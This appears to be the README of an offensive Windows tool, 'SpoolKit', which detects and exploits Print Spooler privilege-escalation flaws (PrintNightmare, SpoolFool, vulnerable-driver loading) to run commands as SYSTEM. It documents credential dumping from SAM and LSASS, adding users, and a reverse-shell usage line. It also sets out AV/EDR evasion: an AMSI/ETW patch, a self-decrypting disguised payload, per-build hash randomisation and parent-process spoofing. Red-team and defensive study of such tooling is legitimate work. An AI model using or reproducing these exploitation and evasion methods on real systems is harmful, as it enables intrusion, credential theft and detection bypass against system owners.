# SpoolKit

A single C# binary (.NET Framework 4.8) that runs **on the target** to detect every
Windows Print Spooler local-privilege-escalation precondition, classify it, and exploit
the classic driver-load LPE to execute a command as `NT AUTHORITY\SYSTEM`.

**Offense-only.** Authorized engagements only. The tool loads a command-runner DLL into
the Print Spooler and executes a command as SYSTEM — you must have written authorization
for the target.

## What it detects (4-tier classification)

| ID | Primitive | CVE |
|----|-----------|-----|
| A1 | Driver-load LPE | CVE-2021-1675 |
| A2 | PrintNightmare RCE/LPE | CVE-2021-34527 |
| A4 | SpoolFool (spool-dir DLL plant) | CVE-2022-21999 |
| B1 | Config DLL-load (Point & Print) | — |
| B5 | MITM / approved-server spoof (detect-only) | — |
| B3/B4 | BYOVD / GDL traversal | CVE-2021-35449 / 38085 / 19363 |

Each vector is classified `not-vulnerable` / `vulnerable-not-exploitable` /
`EXPLOITABLE` / `confirmed`, with evidence (patch build, Point-and-Print policy values,
spooler state, installed drivers).

## Features

- **Detection + classification** — patch/build, `RestrictDriverInstallationToAdministrators`,
  `NoWarningNoElevationOnInstall`, `UpdatePromptSettings`, `EnableLUA`, spooler state,
  and installed printer drivers.
- **Exploitation** — `--exploit classic` (AddPrinterDriverEx → SYSTEM), `--exploit gdl`
  (BYOVD), `--exploit spoolfool`, `--exploit all` (fallback, stop-at-first-SYSTEM).
- **Handoff** — `--dump-creds` (SAM/SYSTEM/SECURITY), `--dump-lsass` (comsvcs MiniDump),
  `--add-user`, `--shell` (reverse PowerShell), `--beacon`.
- **Machine output** — `--machine` / `--quiet` + exit codes (0/1/2) for scripting.
- **Remote triage** — `--scan <cidr>` (SMB/445 reachability).
- **BYOVD delivery** — `--byovd "\\server\share"` installs a remote printer so the
  spooler pulls a vulnerable driver (Concealed Position style); chain with `--exploit gdl`.
- **Airgapped BYOVD** — `--install-driver acid` installs the embedded Lexmark driver
  (ACIDDAMAGE) locally from the binary, no print server or internet needed.
- **MITM detection** — reads `PackagePointAndPrintOnly`, `PackagePointAndPrintServerList`
  and the approved-server `ListofServers` to flag the DNS-spoofable approved-server list
  (itm4n's "PrintNightmare is not Over Yet").
- **Evasion** — XOR-obfuscated embedded payload + `--evasion` AMSI/ETW patch.
- **Cleanup** — auto + standalone `--cleanup`; the payload removes its own driver
  registration as SYSTEM (so a non-admin run leaves no driver behind).

## Usage

```
SpoolKit.exe --help
```

```
  SpoolKit.exe                                        # detect + classify
  SpoolKit.exe --exploit classic --command whoami /all
  SpoolKit.exe --exploit classic --dump-creds
  SpoolKit.exe --exploit classic --shell 10.0.0.1:4444
  SpoolKit.exe --exploit all --machine --quiet        # script across hosts
  SpoolKit.exe --scan 10.0.0.0/24
  SpoolKit.exe --byovd \\server\share --exploit gdl   # pull + exploit a vulnerable driver
  SpoolKit.exe --install-driver acid --exploit gdl    # airgapped: embedded driver -> SYSTEM
```

Exit codes: `0` = exploitable/exploited, `1` = not exploitable/blocked, `2` = error.

## Build

Requires `mono` (`mcs`), `x86_64-w64-mingw32-gcc` (with `objcopy`) and `python3`.

```bash
# build the hardened native payload DLL (self-decrypting stub + encrypted
# .dat2 section, dynamic imports, obfuscated strings), embed it
# (XOR-obfuscated), compile the C# tool
python3 deploy.py            # or run the compile() steps manually
```

`deploy.py` builds and uploads via WinRM; see its header for the lab-assumption details
(credentials come from `$SPOOLKIT_PASS`).

### Payload hardening

The payload DLL written to disk by `--exploit classic` is designed to avoid
static AV/heuristic hits (the previous plaintext build was flagged, e.g.
BitDefender `Gen:Heur:Loregun.16`):

- **Self-decrypting stub** — the payload code lives in the `.dat2` section,
  XOR-encrypted on disk (`payload_build.py`); the plaintext `.text` stub only
  decrypts it in place at load and jumps to it.
- **Dynamic imports** — the import table is reduced to
  `kernel32!LoadLibraryA / GetProcAddress / VirtualProtect`; every other API
  is resolved at runtime via `GetProcAddress`.
- **Obfuscated strings** — every string literal in `payload/payload.c` is
  XOR-encoded at build time and decoded at runtime (`SDEC`).
- **Driver-like disguise** (default `full` flavor) — benign driver-style
  exports (`DrvQueryDriverInfo`, …), a VERSIONINFO + manifest resource and a
  plaintext driver-like string table, so the PE matches the profile of a
  normal print driver DLL instead of a tiny dropper. This layout is validated
  against BitDefender.
- **WMI-mediated process creation** — commands are spawned through
  `Win32_Process.Create`, so the child is parented by `wmiprvse.exe` instead
  of `spoolsv.exe` (no spoolsv → cmd.exe chain for EDRs to flag).
  Privilege-gated handoffs (`--dump-creds`, `--dump-lsass`, `--full-token`)
  fall back to the direct full-SYSTEM-token spawn via a `~m.fulltok` flag.

### Tool hardening

- **Obfuscated SpoolKit strings** — every string literal in `SpoolKit.cs`
  (help text, command builders, CVE names, paths) is XOR/base64-encoded at
  build time (`S(...)` decode at runtime).
- **Encrypted embedded driver** — the Lexmark BYOVD CAB is XOR-encrypted
  before embedding, so vulnerable-driver content is not visible to static
  scans (decoded in `Drivers.cs`).
- **Randomized builds** — SDEC keys, section-encryption seed and embedding
  key are randomized per build: two builds never share a hash (hash-signature
  resistance).
- **Plausible artifact names** — drivers are registered as
  `Universal PCL6 Driver <tag>` and drops use `pcl6_<tag>.dll` instead of
  random-hex dropper names.

The build pipeline is `payload_build.py` (called by `deploy.py` and
`e2e_test.py`): string transform → `gcc -nostdlib -e DllMain` → optional
`.dat2` flag demote → section encryption + checksum fix. Other flavors
(`--variant packed|packed-x|plain|plain-full`) are available for testing.

## Release process

Releases are built automatically by GitHub Actions (`.github/workflows/release.yml`):

```bash
git tag v1.5.0
git push origin v1.5.0     # -> CI builds SpoolKit.exe and creates the release
```

The workflow installs `mingw-w64` + `mono-mcs`, fetches the Lexmark CAB,
builds the payload (`full` flavor), embeds it, compiles `SpoolKit.exe` and
attaches it to the release (`gh release create --generate-notes`). No local
toolchain or manual asset upload is required.

## Layout

```
SpoolKit.cs          main tool (detection + exploitation + handoff)
payload/payload.c    native payload DLL (SYSTEM command runner + token duplication;
                     self-decrypting stub + encrypted .dat2 section)
payload/pad.c        plaintext driver-like string table (legitimacy padding)
payload/version.rc   VERSIONINFO + manifest resource (driver-like disguise)
payload_build.py     payload build pipeline (string transform, gcc, section encrypt;
                     --variant packed|packed-x|plain|full|plain-full)
Payload.cs           auto-generated at build time (XOR-obfuscated embedded payload)
Drivers.cs           embedded BYOVD driver resource loader
drivers/LMUD1o40.cab Lexmark ACIDDAMAGE driver (fetched by deploy.py; embedded as resource)
deploy.py            build + deploy harness
.github/workflows/release.yml  CI: tag v* -> build payload + SpoolKit.exe -> release
e2e_test.py          end-to-end test matrix
test_matrix.py       detection classification matrix
lowpriv_test.py      non-admin LPE test helper
```

## How the exploit works

`AddPrinterDriverEx` is called with a `DRIVER_INFO_2` whose `pConfigFile` points at the
payload DLL. The spooler copies the files and loads the DLL into `spoolsv.exe` (SYSTEM).
The payload's `DllMain` spawns a detached thread that duplicates a **full** SYSTEM token
(the spooler token is reduced — no `SeBackupPrivilege`/`SeDebugPrivilege`) and runs the
command under it, then removes its own driver registration.

The vulnerability is present when either the PrintNightmare patch is missing, or the
Point-and-Print policy is weakened (`RestrictDriverInstallationToAdministrators=0` plus
no elevation prompt). `RestrictDriverInstallationToAdministrators` only binds non-admins,
so the exploit succeeds as admin regardless.

## Notes / limitations

- **BYOVD drivers detected**: Lexmark Universal v2 (ACIDDAMAGE / CVE-2021-35449), Canon TR150
  series (RADIANTDAMAGE / CVE-2021-38085), PCL6 Driver for Universal Print (POISONDAMAGE /
  CVE-2019-19363). SLASHINGDAMAGE (CVE-2020-1300) is not detected — it is patched and
  mechanism-different (CopyFiles-based). Only the Lexmark driver is embedded/exploitable
  (`--install-driver` + `--exploit gdl`); Canon/Ricoh are detect-only (DLL-race exploits
  not implemented).
- **`--install-driver` requires admin** — it runs `pnputil /add-driver` (the driver store
  is admin-only). In a true airgapped + non-admin scenario, the vulnerable driver must be
  pre-installed (or installed via `--byovd` from a print server); the GDL trigger itself
  works from non-admin on workstations.
- **Driver licensing** — the embedded Lexmark CAB is a third-party vendor driver
  (redistributed for authorized security research only, as in `jacob-baines/concealed_position`).
- **GDL (BYOVD)** is client-side — on a server the `AddPrinter` trigger is access-denied
  for standard users (the `--exploit gdl` trigger; `--byovd` delivery still works from a
  server to pull the driver).
- **MITM / approved-server spoof** is detect-only — the exploit is a network attack (DNS
  spoofing), out of the local-only scope.
- **SpoolFool** full exploitation is detect-only on patched builds; it needs a
  pre-Feb-2022 target (Server 2022 < 20348.500, Win10 21H2 < 19044.1526, Server 2019 < 17763.2458).
- **`--scan`** is TCP/445 reachability only; full MS-RPRN patch-status fingerprinting is a
  follow-up.
- **Evasion** is lab-grade (hardened payload + XOR embedding + AMSI/ETW patch);
  reflective loading is not implemented.

## Disclaimer

For authorized red-team engagements and security research only. Misuse is the user's
responsibility.
